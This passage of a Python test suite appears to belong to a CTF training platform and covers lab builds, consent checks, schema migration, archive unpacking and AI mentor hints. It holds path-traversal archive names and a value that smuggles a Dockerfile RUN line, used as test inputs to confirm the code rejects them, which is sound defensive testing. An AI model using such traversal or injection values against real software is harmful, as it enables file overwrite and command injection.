        asyncio.run(ledger.lives.prepare(sid, ctf["id"], {
            "request_id": "build", "acknowledge_local_execution": True, "acknowledge_rootful": True,
        }))
    assert ledger.lives.active(sid)["lab_status"] == "needs_setup"


def test_background_prepare_requires_persisted_selection_consent(ledger):
    sid, ctf = live(ledger)
    with pytest.raises(MemoryConflict, match="approved"):
        ledger.lives.schedule_prepare(sid, ctf["id"], "select")


def test_stop_cancels_background_preparation_and_prevents_launch(ledger, monkeypatch):
    sid = session(ledger)
    ctf = select(ledger, sid, discover(ledger, sid), prepare_lab=True,
                 acknowledge_untrusted_build=True, acknowledge_rootful=True)
    async def run():
        started = asyncio.Event()
        cancelled = asyncio.Event()
        async def build(*args):
            started.set()
            try:
                await asyncio.Event().wait()
            finally:
                cancelled.set()
        async def stop(live_id):
            assert live_id == ctf["id"]
        async def launch(*args):
            pytest.fail("A cancelled preparation must not launch a container.")
        monkeypatch.setattr(ledger.lives.builder, "build", build)
        monkeypatch.setattr(ledger.lives.labs, "stop", stop)
        monkeypatch.setattr(ledger.lives.labs, "launch", launch)
        ledger.lives.schedule_prepare(sid, ctf["id"], "select")
        await started.wait()
        with learner_operation(ledger.memory, sid, "stop_live_ctf"):
            stopped = await ledger.lives.stop(sid, ctf["id"])
        assert cancelled.is_set()
        assert stopped["status"] == stopped["lab_status"] == "stopped"
        assert stopped["build"]["stage"] == "cancelled"
        assert not ledger.lives.jobs
    asyncio.run(run())


def test_schema_v5_to_v6_preserves_existing_columns_and_live_history(tmp_path):
    path = tmp_path / "learner.db"
    with patch("noesis.memory.MIGRATION_6", ""):
        old = MemoryGateway(path)
        sid = old.create_session("Existing history")["id"]
    source = {**SOURCE, "skill_id": "web.client.xss", "ontology_version": "web-0.1",
              "training_goal": "xss"}
    source["snapshot_hash"] = content_hash(source)
    with old.connect() as db:
        assert db.execute("PRAGMA user_version").fetchone()[0] == 5
        db.execute("INSERT INTO archive_candidates VALUES (?, ?, NULL, ?, ?)",
                   ("archive_" + "a" * 32, sid, json.dumps(source), "2026-12-01"))
        columns = {r["name"]: [c["name"] for c in db.execute(f'PRAGMA table_info("{r["name"]}")')]
                   for r in db.execute("SELECT name FROM sqlite_master WHERE type='table'")}
        before = {t: [tuple(r) for r in db.execute(f'SELECT * FROM "{t}" ORDER BY rowid')] for t in columns}
    new = MemoryGateway(path)
    with new.connect() as db:
        assert db.execute("PRAGMA user_version").fetchone()[0] == 7
        assert db.execute("PRAGMA integrity_check").fetchone()[0] == "ok"
        assert not db.execute("PRAGMA foreign_key_check").fetchall()
        for table, names in columns.items():
            selected = ",".join('"' + n + '"' for n in names)
            assert [tuple(r) for r in db.execute(f'SELECT {selected} FROM "{table}" ORDER BY rowid')] == before[table]
    assert LearningEvidence(new).lives.state(sid)["recommendations"][0]["title"] == SOURCE["title"]


@pytest.mark.parametrize("kind,bad", [
    ("zip", "../escape"), ("zip", "/escape"), ("zip", r"..\escape"),
    ("tar", "../escape"), ("tar", "/escape"), ("tar", r"\escape"),
])
def test_bundled_source_rejects_traversal_before_writing(tmp_path, kind, bad):
    import io
    import tarfile
    import zipfile
    source = tmp_path / "source"
    source.mkdir()
    if kind == "zip":
        with zipfile.ZipFile(source / "source.zip", "w") as bundle:
            bundle.writestr(bad, b"untrusted")
    else:
        with tarfile.open(source / "source.tgz", "w:gz") as bundle:
            member = tarfile.TarInfo(bad)
            member.size = len(b"untrusted")
            bundle.addfile(member, io.BytesIO(b"untrusted"))
    with pytest.raises(MemoryConflict, match="unsafe"):
        CtfArchive._unpack_bundled_source(source, tmp_path / "unpacked")
    assert not (tmp_path / "escape").exists()


def test_loopback_relay_shutdown_closes_existing_connections():
    async def run():
        remote_connected = asyncio.Event()
        remote_closed = asyncio.Event()
        async def remote(reader, writer):
            remote_connected.set()
            try:
                await reader.read()
            finally:
                writer.close()
                remote_closed.set()
        target = await asyncio.start_server(remote, "127.0.0.1", 0)
        forwarder = LoopbackForwarder("127.0.0.1", target.sockets[0].getsockname()[1])
        try:
            url = await forwarder.start()
            reader, writer = await asyncio.open_connection("127.0.0.1", int(url.rsplit(":", 1)[1]))
            await asyncio.wait_for(remote_connected.wait(), timeout=2)
            await forwarder.close()
            assert await asyncio.wait_for(reader.read(), timeout=2) == b""
            await asyncio.wait_for(remote_closed.wait(), timeout=2)
            assert not forwarder.clients
            writer.close()
            await writer.wait_closed()
        finally:
            await forwarder.close()
            target.close()
            await target.wait_closed()
    asyncio.run(run())


def test_auto_builder_rejects_missing_flag_adapter(tmp_path):
    class Archive:
        def materialize(self, record, destination):
            destination.mkdir()
            (destination / "index.html").write_text("<h1>No flag contract</h1>")
            return destination
    builder = AutoLabBuilder(Archive(), None, tmp_path / "builds")
    async def report(*args):
        pass
    with pytest.raises(MemoryConflict, match="flag adapter"):
        asyncio.run(builder.build("live_" + "a" * 32, SOURCE, report))
    assert not list((tmp_path / "builds").iterdir())


@pytest.mark.parametrize("entry", ['app.js"\nRUN echo bad\n#', "../app.js", "/app.js", {"invalid": True}])
def test_node_entrypoint_cannot_inject_generated_dockerfile(tmp_path, entry):
    (tmp_path / "package.json").write_text(json.dumps({"main": entry}))
    with pytest.raises(MemoryConflict, match="startup"):
        detect_profile(tmp_path)


def test_runtime_placeholder_substitution_needs_file_not_directory_write_access(tmp_path):
    import os
    import subprocess
    from noesis.auto_labs import ENTRY
    source = tmp_path / "source"
    source.mkdir()
    flag_file = source / "flag.txt"
    flag_file.write_text("__NOESIS_FLAG__")
    script = tmp_path / "entrypoint.sh"
    script.write_text(ENTRY.replace("/app /usr/share/noesis/html /var/www/html", str(source)))
    source.chmod(0o500)
    try:
        subprocess.run(["sh", str(script), "true"], env={**os.environ, "NOESIS_FLAG": "noesis{test}"},
                       check=True, capture_output=True, timeout=5)
        assert flag_file.read_text() == "noesis{test}"
    finally:
        source.chmod(0o700)


def test_reviewed_recipe_launch_also_requires_rootful_acknowledgment(ledger, monkeypatch):
    sid, ctf = live(ledger)
    recipe(ledger)
    monkeypatch.setattr(type(ledger.lives.labs), "runtime_mode", property(lambda self: "rootful_hardened"))
    with learner_operation(ledger.memory, sid, "launch_live_ctf"), pytest.raises(MemoryConflict, match="rootful"):
        asyncio.run(ledger.lives.launch(sid, ctf["id"], {
            "request_id": "launch", "acknowledge_local_execution": True,
        }))
    assert ledger.lives.active(sid)["lab_status"] == "needs_setup"


@pytest.mark.parametrize("query,skill", [
    ("csrf", "web.authentication"), ("ssti", "web.source_review"), ("xxe", "web.source_review"),
])
def test_topics_without_dedicated_competencies_use_observable_related_skills(ledger, query, skill):
    sid = session(ledger)
    with learner_operation(ledger.memory, sid, "search_ctf_archive"):
        result = asyncio.run(ledger.lives.search(sid, {"query": query}))
    assert result["entries"][0]["skill_id"] == skill


def test_paid_hint_preserves_main_conversation_history_and_attributes_mentor(tmp_path, monkeypatch):
    def team(config, model_id=None, *, agent_sessions=None, hint_only=False):
        return build_team(
            TestModel(custom_output_text="Check the token boundary." if hint_only else "Welcome back!"),
            enabled_tools={"mentor"},
        )
    monkeypatch.setattr("noesis.web.build_team_for", team)
    with TestClient(create_app(Settings(data_dir=tmp_path, model="test-model", base_url="http://localhost:11434"))) as client:
        learning = client.app.state.learning
        fake_archive(learning, monkeypatch)
        sid, _ = live(learning)
        first = client.post("/api/chat", json={"session_id": sid, "request_id": "turn-1", "message": "Hello"})
        assert "event: done" in first.text
        before_history, _ = learning.memory.histories(sid)
        assert len(before_history) > 0
        hint = client.post("/api/chat", json={"session_id": sid, "request_id": "turn-hint", "message": "/hint Give me a nudge"})
        assert "event: done" in hint.text
        assert '"agents": ["mentor"]' in hint.text
        after_history, _ = learning.memory.histories(sid)
        assert after_history == before_history


def test_archive_index_refreshes_when_stale_and_falls_back_when_offline(tmp_path, monkeypatch):
    archive = CtfArchive(tmp_path / "archive", index_ttl_seconds=10)
    repo = archive.root / "metadata.git"
    repo.mkdir(parents=True)
    calls = []
    sha2 = "b" * 40
    should_fail_fetch = {"flag": False}

    def fake_git(args, timeout=90, max_output=16_000_000):
        calls.append(args)
        if "fetch" in args:
            if should_fail_fetch["flag"]:
                raise MemoryConflict("offline")
            return b""
        if "rev-parse" in args:
            return ((sha2 if any("fetch" in c for c in calls) and not should_fail_fetch["flag"] else SHA) + "\n").encode()
        if "ls-tree" in args:
            return b"ctfs/X/2026/web/fresh/README.md\x00"
        raise AssertionError(f"Unexpected git args: {args}")

    monkeypatch.setattr(archive, "_git", fake_git)
    rev1, names1 = archive.index()
    assert rev1 == sha2 and names1 == ["ctfs/X/2026/web/fresh/README.md"]
    assert any("fetch" in c for c in calls)

    # Subsequent call within TTL uses cache without calling git again.
    call_count = len(calls)
    assert archive.index() == (rev1, names1)
    assert len(calls) == call_count

    # Explicit refresh when offline keeps the existing pinned local metadata.
    should_fail_fetch["flag"] = True
    rev2, names2 = archive.index(refresh=True)
    assert rev2 == SHA and names2 == ["ctfs/X/2026/web/fresh/README.md"]


def test_paid_hint_includes_recent_learner_progress_without_leaking_flags(tmp_path, monkeypatch):
    from pydantic_ai.models.function import FunctionModel

    captured_prompts = []

    async def fake_stream(messages, info):
        for msg in messages:
            for part in getattr(msg, "parts", []):
                content = getattr(part, "content", "")
                if isinstance(content, str):
                    captured_prompts.append(content)
        yield "Check the header returned by OPTIONS."

    def team(config, model_id=None, *, agent_sessions=None, hint_only=False):
        return build_team(
            FunctionModel(stream_function=fake_stream),
            enabled_tools={"mentor"} if hint_only else {"mentor", "archivist"},
        )

    monkeypatch.setattr("noesis.web.build_team_for", team)
    with TestClient(create_app(Settings(data_dir=tmp_path))) as client:
        client.put("/api/settings", json={"default_model": "fake"})
        learning = client.app.state.learning
        fake_archive(learning, monkeypatch)
        sid, _ = live(learning)
        client.post(
            "/api/chat",
            json={"session_id": sid, "request_id": "turn-1", "message": "I tried GET /api/diagnostics and got 405 noesis{secret}"},
        )
        captured_prompts.clear()
        res = client.post(
            "/api/chat",
            json={"session_id": sid, "request_id": "turn-hint", "message": "/hint What next?"},
        )
        assert "event: done" in res.text
        joined = "\n".join(captured_prompts)
        assert "I tried GET /api/diagnostics and got 405" in joined
        assert "noesis{secret}" not in joined


@pytest.mark.parametrize(
    "source_files,description,writeup_text,expected_mode,expected_basis",
    [
        (["README.md"], "Solve the challenge online.", "", "not_required", "archive_no_attachments"),
        (["README.md", "handout.zip"], "Web challenge", "", "required", "archive_handout"),
        (["README.md", "dist/app.py", "dist/Dockerfile"], "Web challenge", "", "required", "archive_handout"),
        (["README.md", "sandevistan.zip"], "Web challenge", "", "required", "archive_handout"),
        (["README.md", "app.py"], "Web challenge", "", "required", "archive_handout"),
        (["README.md", "Dockerfile", "flag.txt", "src/app.py"], "This is a black-box web challenge.", "", "not_required", "archive_readme"),
        (["README.md", "Dockerfile", "flag.txt", "src/app.py"], "Source code is provided for audit.", "", "required", "archive_readme"),
        (["README.md", "Dockerfile", "flag.txt", "src/app.py"], "Solve the login flow.", "This was a blackbox web task without source.", "not_required", "writeup_signal"),
        (["README.md", "Dockerfile", "flag.txt", "src/app.py"], "Solve the login flow.", "We are given the source code and notice a parser bug.", "required", "writeup_signal"),
        (["README.md", "Dockerfile", "flag.txt", "src/app.py", "public/style.css"], "Standard login portal.", "", "unknown", "archive_server_files"),
    ],
)
def test_assess_source_requirement_classifies_web_challenges_honestly(
    source_files, description, writeup_text, expected_mode, expected_basis,
):
    result = assess_source_requirement(source_files, description=description, writeup_text=writeup_text)
    assert result["mode"] == expected_mode
    assert result["basis"] == expected_basis
    assert result["verified"] is False
    assert result["label"] and result["reason"]


def test_ctf_research_and_live_state_expose_source_requirement(ledger, monkeypatch):
    sid = session(ledger)
    candidate = discover(ledger, sid)
    assert candidate["source_requirement"]["mode"] == "unknown"
    assert candidate["source_requirement"]["verified"] is False

    ctf = select(ledger, sid, candidate)
    assert ctf["source_requirement"]["mode"] == "unknown"

    state = ledger.lives.state(sid)
    assert state["recommendations"][0]["source_requirement"]["mode"] == "unknown"
    assert state["ctfs"][0]["source_requirement"]["mode"] == "unknown"

    library = ledger.lives.library()
    assert library["ctfs"][0]["source_requirement"]["mode"] == "unknown"

    # Writeup signals refine an ambiguous server-file archive entry into white-box/black-box.
    research = CtfResearch()
    monkeypatch.setattr(research, "_writeup_rows", lambda topic: [{
        "event": "Example 2025", "event_url": "https://ctftime.org/event/1",
        "task": "Chained", "tags": ["web"], "url": "https://ctftime.org/writeup/1",
        "task_url": "https://ctftime.org/task/1",
    }])
    monkeypatch.setattr(
        research,
        "_read_writeup",
        lambda row: (row["url"], "This was a black-box challenge without source code. " * 20, 180, 1),
    )
    enriched, _ = research.enrich("web", [dict(SOURCE)])
    assert enriched[0]["source_requirement"]["mode"] == "not_required"
    assert enriched[0]["source_requirement"]["basis"] == "writeup_signal"
    assert any("without server source" in r for r in enriched[0]["assessment"]["reasons"])


def test_chat_streams_challenge_cards_and_persists_task_challenges(tmp_path, monkeypatch):
    from pydantic_ai.models.function import DeltaToolCall, DeltaToolCalls

    def fake_team(config, model_id=None, *, agent_sessions=None, hint_only=False):
        def model(messages, info):
            if any(isinstance(p, ToolReturnPart) for m in messages for p in m.parts):
                return ModelResponse(parts=[TextPart(content="Found 1 web challenge below — pick a card to inspect or launch.")])
            return ModelResponse(parts=[ToolCallPart("ctf_archive_search", {"query": "web chain"})])

        async def stream(messages, info):
            if any(isinstance(p, ToolReturnPart) for m in messages for p in m.parts):
                yield "Found 1 web challenge below — pick a card to inspect or launch."
            else:
                yield DeltaToolCalls({0: DeltaToolCall(name="ctf_archive_search", json_args='{"query": "web chain"}')})

        return build_team(
            FunctionModel(model, stream_function=stream),
            enabled_tools={"archivist", "ctf_archive_search"},
            agent_sessions=agent_sessions,
        )

    monkeypatch.setattr("noesis.web.build_team_for", fake_team)
    with TestClient(create_app(Settings(data_dir=tmp_path))) as client:
        client.put("/api/settings", json={"default_model": "fake"})
        learning = client.app.state.learning
        fake_archive(learning, monkeypatch)
        sid = client.post("/api/sessions", json={"goal": "Find JWT web CTFs"}).json()["id"]

        res = client.post(
            "/api/chat",
            json={"session_id": sid, "request_id": "turn-cards", "message": "find me web chain CTFs"},
        )
        assert res.status_code == 200
        events = []
        for block in res.text.split("\n\n"):
            if block.startswith("event: "):
                ev, data = block.split("\n", 1)
                events.append((ev[7:], json.loads(data[6:])))
        ev_map = dict(events)
        assert "challenges" in ev_map
        cards = ev_map["challenges"]["challenges"]
        assert len(cards) == 1
        assert cards[0]["title"] == "Chained"
        assert "source_requirement" in cards[0]

        # Reloading the session preserves task_challenges without mutating messages.
        task_id = ev_map["task"]["task_id"]
        restored = client.get(f"/api/sessions/{sid}").json()
        assert task_id in restored["task_challenges"]
        assert restored["task_challenges"][task_id][0]["title"] == "Chained"
        assert "history" not in json.dumps(restored)
